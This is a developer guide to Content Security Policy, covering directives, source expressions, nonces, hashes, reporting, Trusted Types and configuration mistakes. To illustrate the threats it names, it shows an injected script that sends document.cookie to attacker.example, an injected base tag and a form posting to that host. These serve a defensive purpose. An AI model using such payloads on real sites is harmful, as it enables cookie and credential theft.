# Content Security Policy (CSP)

**Content Security Policy (CSP)** is a browser security mechanism that allows websites to define which sources of content the browser is permitted to load and execute.

CSP is primarily used to reduce the risk and impact of attacks such as:

* Cross-Site Scripting (XSS).
* Unauthorized script execution.
* Data injection.
* Clickjacking (through frame-related directives).
* Loading malicious resources from untrusted sources.

A website can use CSP to restrict scripts, stylesheets, images, fonts, frames, connections, and other resources.

For example, a website may allow JavaScript only from its own origin:

```http
Content-Security-Policy: script-src 'self'
```

The browser enforces this policy and blocks scripts that violate it.

# 🗁 Why CSP Is Needed

Web applications frequently load resources from different sources:

* First-party application servers.
* Content Delivery Networks (CDNs).
* Third-party APIs.
* Analytics platforms.
* Advertising services.
* External font providers.

If an attacker injects malicious content into a vulnerable application, that content may attempt to execute JavaScript or load unauthorized resources.

CSP provides an additional security layer by restricting which resources the browser trusts.

For example, without an appropriate CSP, an injected script might execute:

```html
<script>
  fetch("https://attacker.example/collect?data=" + document.cookie);
</script>
```

A restrictive CSP can block inline script execution and prevent connections to unauthorized destinations.

CSP is a defense-in-depth mechanism. It does not replace secure coding practices or output encoding.

# 🗁 How CSP Works

A website sends a CSP policy through an HTTP response header.

Example:

```http
Content-Security-Policy: default-src 'self'
```

The browser reads the policy and applies its directives to relevant resource-loading and execution operations.

For example:

```http
Content-Security-Policy: default-src 'self'; img-src 'self' https://cdn.example.com
```

This policy:

* Restricts resources to the website's own origin by default.
* Allows images from the website's own origin.
* Also allows images from `https://cdn.example.com`.
* Blocks images from other unauthorized sources.

The browser evaluates each resource against the applicable directives.

# 🗁 Configuring CSP Through HTTP Headers

The recommended way to configure CSP for normal web applications is through the HTTP response header.

Example:

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' https://cdn.example.com
```

A server can send this header with its HTML response.

Example using Node.js and Express:

```javascript
import express from "express";

const app = express();

app.use((req, res, next) => {
  res.setHeader(
    "Content-Security-Policy",
    "default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' https://cdn.example.com"
  );

  next();
});

app.get("/", (req, res) => {
  res.send("<h1>Secure Application</h1>");
});

app.listen(3000);
```

For production applications, CSP policies should be designed around the actual resources the application needs.

# 🗁 Configuring CSP with HTML Meta Tags

CSP can also be defined using an HTML `meta` element.

Example:

```html
<meta
  http-equiv="Content-Security-Policy"
  content="default-src 'self'; img-src 'self' https://cdn.example.com"
/>
```

The browser applies the policy to content processed after the meta element.

However, meta-based CSP has limitations:

* It does not support every CSP feature.
* `frame-ancestors` cannot be used through a meta policy.
* `report-uri` and `report-to` are not supported through a meta policy.
* Policies cannot use directives that must be processed before the document is parsed.

For production security policies, HTTP response headers are generally preferred.

# 🗁 Understanding CSP Directives

A **directive** specifies which resources or operations are controlled by a CSP policy.

Common directives include:

| Directive | Purpose |
| --- | --- |
| `default-src` | Fallback policy for several resource types |
| `script-src` | Controls JavaScript sources |
| `style-src` | Controls stylesheet sources |
| `img-src` | Controls image sources |
| `font-src` | Controls font sources |
| `connect-src` | Controls connections such as Fetch, XHR, WebSocket, and EventSource |
| `media-src` | Controls audio and video sources |
| `object-src` | Controls plugin-related resources such as object and embed |
| `frame-src` | Controls sources that can be loaded into nested browsing contexts |
| `frame-ancestors` | Controls which parents may embed the current document |
| `base-uri` | Restricts URLs allowed in the document's `base` element |
| `form-action` | Restricts destinations for form submissions |
| `manifest-src` | Controls web application manifest sources |
| `worker-src` | Controls worker script sources |
| `child-src` | Fallback for worker and frame-related loading where applicable |
| `upgrade-insecure-requests` | Requests upgrading insecure resource URLs to secure schemes |
| `block-all-mixed-content` | Blocks mixed content; obsolete in modern browsers |

# 🗁 default-src

`default-src` defines a fallback source list for directives that do not have their own explicit policy.

Example:

```http
Content-Security-Policy: default-src 'self'
```

This establishes the website's own origin as the default permitted source.

A more specific directive overrides the fallback for its resource type.

```http
Content-Security-Policy: default-src 'self'; img-src https://cdn.example.com
```

In this example:

* Scripts use the default policy.
* Styles use the default policy.
* Fonts use the default policy.
* Images use the explicitly configured image policy.

An important detail: `default-src` is not a universal restriction for every CSP directive. Directives such as `base-uri`, `form-action`, and `frame-ancestors` do not fall back to it.

# 🗁 script-src

`script-src` controls which JavaScript resources and execution patterns are permitted.

Example:

```http
Content-Security-Policy: script-src 'self'
```

This allows scripts from the document's own origin.

It blocks unauthorized external scripts and inline script execution.

Consider:

```html
<script src="/assets/app.js"></script>

<script>
  console.log("Hello");
</script>
```

The external same-origin script can load, but the inline script is blocked under this policy.

Other useful script-related directives include:

* `script-src-elem`: Controls script elements.
* `script-src-attr`: Controls inline event-handler attributes.

These directives provide more specific control than `script-src`.

# 🗁 style-src

`style-src` controls which stylesheets and style sources are permitted.

Example:

```http
Content-Security-Policy: style-src 'self'
```

This allows same-origin stylesheets.

It blocks unauthorized external stylesheets and inline style execution patterns.

Example:

```html
<link rel="stylesheet" href="/styles/app.css" />

<style>
  body {
    background: white;
  }
</style>
```

The external stylesheet can load, while the inline style block is blocked unless the policy authorizes it.

Related directives include:

* `style-src-elem`
* `style-src-attr`

# 🗁 img-src

`img-src` controls permitted image sources.

Example:

```http
Content-Security-Policy: img-src 'self' https://images.example.com
```

Allowed:

```html
<img src="/images/logo.png" alt="Logo" />

<img
  src="https://images.example.com/banner.jpg"
  alt="Banner"
/>
```

An image from an unauthorized external domain is blocked.

The `data:` source can be permitted when necessary:

```http
Content-Security-Policy: img-src 'self' data:
```

Allowing `data:` should be based on actual application requirements.

# 🗁 connect-src

`connect-src` controls script-driven network connections.

It applies to APIs and mechanisms such as:

* `fetch()`
* `XMLHttpRequest`
* WebSocket
* EventSource
* `navigator.sendBeacon()`

Example:

```http
Content-Security-Policy: connect-src 'self' https://api.example.com
```

The application can connect to its own origin and the specified API origin.

Example:

```javascript
fetch("https://api.example.com/users");
```

A connection to an unauthorized origin is blocked by the browser.

For WebSocket connections, configure the appropriate WebSocket scheme and host, such as `wss://socket.example.com`, when required.

# 🗁 frame-src

`frame-src` controls which sources can be loaded into nested browsing contexts, such as iframes.

Example:

```http
Content-Security-Policy: frame-src https://video.example.com
```

The document can embed content from the permitted video origin.

Example:

```html
<iframe
  src="https://video.example.com/embed/123"
  title="Video"
></iframe>
```

Other iframe sources are blocked.

# 🗁 frame-ancestors

`frame-ancestors` controls which websites are allowed to embed the current document.

Example:

```http
Content-Security-Policy: frame-ancestors 'self'
```

This permits embedding by pages from the same origin.

To prevent all framing:

```http
Content-Security-Policy: frame-ancestors 'none'
```

To permit a specific parent:

```http
Content-Security-Policy: frame-ancestors 'self' https://portal.example.com
```

`frame-ancestors` is particularly important for clickjacking protection.

It differs from `frame-src`:

* `frame-src` controls what your page can embed.
* `frame-ancestors` controls who can embed your page.

# 🗁 base-uri

`base-uri` restricts the URLs that can be used in the document's `base` element.

Example:

```http
Content-Security-Policy: base-uri 'self'
```

This prevents an injected `base` element from redirecting relative URLs to an unauthorized origin.

Example:

```html
<base href="https://attacker.example/" />
```

The browser blocks this base URL when it violates the policy.

# 🗁 form-action

`form-action` controls where forms can submit their data.

Example:

```http
Content-Security-Policy: form-action 'self'
```

This allows forms to submit only to the document's own origin.

Example:

```html
<form action="https://attacker.example/collect" method="POST">
  <input name="email" type="email" />
  <button type="submit">Submit</button>
</form>
```

The browser blocks the submission when its destination violates the policy.

# 🗁 object-src

`object-src` controls resource loading through elements such as:

* `object`
* `embed`

A restrictive policy is:

```http
Content-Security-Policy: object-src 'none'
```

Most modern applications do not need these legacy plugin-related resource types.

Disabling them reduces unnecessary attack surface.

# 🗁 worker-src

`worker-src` controls the sources from which workers can be loaded.

It applies to mechanisms such as:

* Web Workers.
* Shared Workers.
* Service Workers.

Example:

```http
Content-Security-Policy: worker-src 'self'
```

This permits worker scripts from the same origin.

If `worker-src` is absent, CSP uses its applicable fallback chain, which can include `child-src`, `script-src`, and `default-src`.

# 🗁 CSP Source Expressions

CSP directives use source expressions to describe permitted sources.

Common expressions include:

| Source Expression | Meaning |
| --- | --- |
| `'self'` | Same origin as the protected document |
| `'none'` | No sources permitted |
| `*` | Broadly permits network schemes and hosts, subject to CSP rules |
| `https:` | Sources using HTTPS |
| `http:` | Sources using HTTP |
| `data:` | Data URLs |
| `blob:` | Blob URLs |
| `'unsafe-inline'` | Allows certain inline execution or styles, depending on directive |
| `'unsafe-eval'` | Allows certain string-to-code execution mechanisms |
| `'strict-dynamic'` | Trusts scripts dynamically loaded by nonce- or hash-authorized scripts in supporting browsers |

Source expressions are interpreted according to the directive in which they appear.

# 🗁 CSP Nonces

A **nonce** is a cryptographically random, unpredictable value generated for a response.

It allows specific inline scripts or styles to execute without enabling all inline content.

Example HTTP response:

```http
Content-Security-Policy: script-src 'self' 'nonce-random-value'
```

HTML:

```html
<script nonce="random-value">
  console.log("Authorized inline script");
</script>

<script>
  console.log("Unauthorized inline script");
</script>
```

The first script is allowed because its nonce matches the policy.

The second script is blocked.

Important nonce requirements:

* Generate a new unpredictable nonce for each response.
* Use a cryptographically secure random generator.
* Use the same nonce in the response header and authorized HTML elements.
* Never reuse predictable or hardcoded nonce values.
* Do not expose nonce values through attacker-controlled content.

Nonces are especially useful for server-rendered applications that need controlled inline scripts.

# 🗁 CSP Hashes

A CSP hash allows specific inline scripts or styles based on their exact content.

Example JavaScript:

```html
<script>
  console.log("Trusted script");
</script>
```

A corresponding CSP hash can authorize that exact script:

```http
Content-Security-Policy: script-src 'sha256-BASE64_HASH_VALUE'
```

The hash must be calculated from the exact script content using the required algorithm and encoding.

Supported hash algorithms include:

* SHA-256
* SHA-384
* SHA-512

If the script content changes, its hash must be recalculated.

Hashes are useful for static inline scripts that do not need a per-response nonce.

# 🗁 CSP unsafe-inline

`'unsafe-inline'` allows certain inline scripts or styles.

Example:

```http
Content-Security-Policy: script-src 'self' 'unsafe-inline'
```

This can permit inline script execution, including inline event-handler attributes, depending on the applicable policy and browser behavior.

Example:

```html
<button onclick="alert('Hello')">
  Click Me
</button>
```

Allowing inline scripts weakens CSP's ability to prevent many XSS attacks.

Avoid using `'unsafe-inline'` in production policies whenever possible.

Prefer nonces or hashes for legitimate inline scripts.

# 🗁 CSP unsafe-eval

`'unsafe-eval'` allows certain JavaScript string-to-code execution mechanisms.

Examples include:

```javascript
eval("console.log('Hello')");

new Function("console.log('Hello')")();
```

Without `'unsafe-eval'`, these operations are restricted under applicable script policies.

Some development tools or legacy libraries may depend on these mechanisms.

Avoid enabling `'unsafe-eval'` in production unless there is a clearly justified requirement.

# 🗁 CSP strict-dynamic

`'strict-dynamic'` allows trust to propagate from nonce- or hash-authorized scripts to scripts they dynamically load.

Example policy:

```http
Content-Security-Policy: script-src 'nonce-random-value' 'strict-dynamic'
```

Consider an authorized script:

```html
<script nonce="random-value">
  const script = document.createElement("script");

  script.src = "/assets/feature.js";

  document.head.appendChild(script);
</script>
```

In browsers supporting `'strict-dynamic'`, the dynamically loaded script can inherit trust from the authorized script.

This can provide more flexible script management than maintaining long lists of trusted script hosts.

It must be designed carefully because trusting a script also means trusting its script-loading behavior.

# 🗁 Report-Only Mode

CSP provides a reporting mode that allows developers to observe policy violations without blocking resources.

Use:

```http
Content-Security-Policy-Report-Only: default-src 'self'
```

In this mode:

* The browser evaluates the policy.
* Violating resources are not blocked by this policy.
* Violation reports may be generated if reporting is configured.
* Developers can identify resources that need policy adjustments.

Report-only mode is useful when introducing CSP into an existing application.

It helps identify dependencies before enabling enforcement.

# 🗁 CSP Violation Reporting

CSP can report policy violations to a configured reporting endpoint.

Modern deployments commonly use the `Reporting-Endpoints` header with the `report-to` directive.

Example:

```http
Reporting-Endpoints: csp-endpoint="https://example.com/csp-reports"

Content-Security-Policy: default-src 'self'; report-to csp-endpoint
```

The browser can send violation reports to the configured endpoint.

An older reporting mechanism uses `report-uri`:

```http
Content-Security-Policy: default-src 'self'; report-uri /csp-report
```

`report-uri` is deprecated in favor of modern reporting mechanisms, but remains supported in some browsers.

A reporting endpoint should validate and safely process incoming reports. Reports are untrusted input and can contain sensitive URL information.

# 🗁 CSP Upgrade Insecure Requests

`upgrade-insecure-requests` instructs the browser to upgrade insecure resource URLs to secure schemes where applicable.

Example:

```http
Content-Security-Policy: upgrade-insecure-requests
```

A resource referenced as:

```html
<img src="http://example.com/image.jpg" alt="Image" />
```

can be upgraded to an HTTPS request.

This directive is useful during HTTPS migrations.

It does not replace proper HTTPS configuration or guarantee that an HTTPS version of every resource exists.

# 🗁 CSP and Multiple Policies

A response can contain multiple enforced CSP policies.

Example:

```http
Content-Security-Policy: default-src 'self'
Content-Security-Policy: img-src https://cdn.example.com
```

The browser enforces both policies.

A resource must satisfy all applicable enforced policies.

The policies are not merged by simply allowing the broadest source list.

Adding another policy generally makes the effective restrictions more restrictive, not less restrictive.

Report-only policies are evaluated separately and do not directly block resources.

# 🗁 CSP and Cross-Site Scripting

Cross-Site Scripting (XSS) occurs when an attacker can cause malicious scripts to execute in another user's browser.

Example of an unsafe operation:

```javascript
const params = new URLSearchParams(location.search);

document.querySelector("#output").innerHTML =
  params.get("message");
```

If an attacker supplies HTML containing executable content, this code can create an XSS vulnerability.

A restrictive CSP can reduce the impact of some script-injection attacks.

However, CSP is not a substitute for secure DOM manipulation.

Prefer:

```javascript
const params = new URLSearchParams(location.search);

document.querySelector("#output").textContent =
  params.get("message");
```

Additional protections include:

* Context-aware output encoding.
* Safe DOM APIs.
* Input validation.
* Secure templating.
* Avoiding unsafe HTML insertion.
* Trusted Types where supported and appropriate.

# 🗁 CSP and Trusted Types

Trusted Types is a browser security mechanism that helps prevent DOM-based XSS by controlling assignments to certain dangerous DOM injection sinks.

CSP can enforce Trusted Types policies.

Example:

```http
Content-Security-Policy: require-trusted-types-for 'script'
```

A policy can define permitted transformations:

```javascript
const policy = trustedTypes.createPolicy("app", {
  createHTML(input) {
    return sanitizeHTML(input);
  },
});
```

Usage:

```javascript
element.innerHTML = policy.createHTML(
  "<strong>Safe content</strong>"
);
```

The sanitizer must correctly remove dangerous content.

Trusted Types does not automatically make arbitrary HTML safe. Its effectiveness depends on correctly designed policies and sanitization.

# 🗁 Practical CSP Configuration

A restrictive baseline policy for an application with same-origin resources might look like this:

```http
Content-Security-Policy:
  default-src 'self';
  base-uri 'self';
  object-src 'none';
  frame-ancestors 'none';
  form-action 'self';
  script-src 'self';
  style-src 'self';
  img-src 'self';
  font-src 'self';
  connect-src 'self';
  worker-src 'self'
```

This policy:

* Allows resources from the application's own origin by default.
* Restricts scripts and styles to same-origin resources.
* Blocks plugin-related resources.
* Prevents other origins from embedding the application.
* Restricts form submissions to the same origin.
* Restricts connections and worker scripts.

Real applications may need additional trusted origins, nonces, hashes, or other directives.

A CSP should be tested against the application's actual architecture before enforcement.

# 🗁 Debugging CSP in Browser DevTools

Browser Developer Tools provide useful information about CSP violations.

Open the Console panel and look for messages such as:

```text
Refused to execute inline script because it violates
the following Content Security Policy directive:
"script-src 'self'".
```

To investigate:

* Open the browser Console.
* Identify the blocked resource or execution operation.
* Read the violated directive.
* Inspect the document's CSP response headers in the Network panel.
* Check whether the policy comes from an HTTP header or meta element.
* Verify whether the resource should actually be trusted.
* Update the policy only when the resource is legitimate.

The Network panel can also help identify blocked scripts, stylesheets, images, and connections.

# 🗁 Common CSP Mistakes

**Using only default-src**

A policy such as:

```http
Content-Security-Policy: default-src 'self'
```

is a useful starting point, but does not explicitly restrict directives such as `base-uri`, `form-action`, and `frame-ancestors`.

Configure these separately when needed.

**Allowing unsafe-inline unnecessarily**

This weakens script and style restrictions.

Prefer nonces, hashes, and external resource files.

**Using wildcard sources everywhere**

Example:

```http
Content-Security-Policy: default-src *
```

This provides weak resource restrictions.

Use explicit trusted sources.

**Using CSP as the only XSS defense**

CSP is an additional security layer, not a replacement for output encoding and safe DOM practices.

**Deploying a restrictive policy without testing**

A policy can break legitimate application functionality.

Use report-only mode and review violations before enforcement.

**Trusting entire third-party domains**

Allowing a third-party domain may authorize more resources than intended, especially if that domain hosts user-controlled content or unrelated applications.

Prefer narrowly scoped trust and stronger script authorization mechanisms.

# 🗁 Best Practices

* Deliver CSP through HTTP response headers.
* Start with a restrictive policy and expand only when necessary.
* Use report-only mode when introducing a policy.
* Prefer nonces or hashes instead of `'unsafe-inline'`.
* Avoid `'unsafe-eval'` in production.
* Set `object-src 'none'` unless plugin resources are required.
* Configure `base-uri` explicitly.
* Configure `frame-ancestors` to control embedding.
* Restrict `form-action` to trusted destinations.
* Limit `connect-src` to required APIs and services.
* Avoid unnecessary wildcard source expressions.
* Use Trusted Types where appropriate.
* Monitor CSP violation reports.
* Review third-party scripts and dependencies.
* Test policies across supported browsers and application routes.

# 🗁 Related Topics

* Same-Origin Policy (SOP)
* Cross-Origin Resource Sharing (CORS)
* Clickjacking
* Secure Contexts
* Cross-Site Scripting (XSS)
* Cross-Site Request Forgery (CSRF)
* Trusted Types
* HTTP Security Headers
* Browser Developer Tools
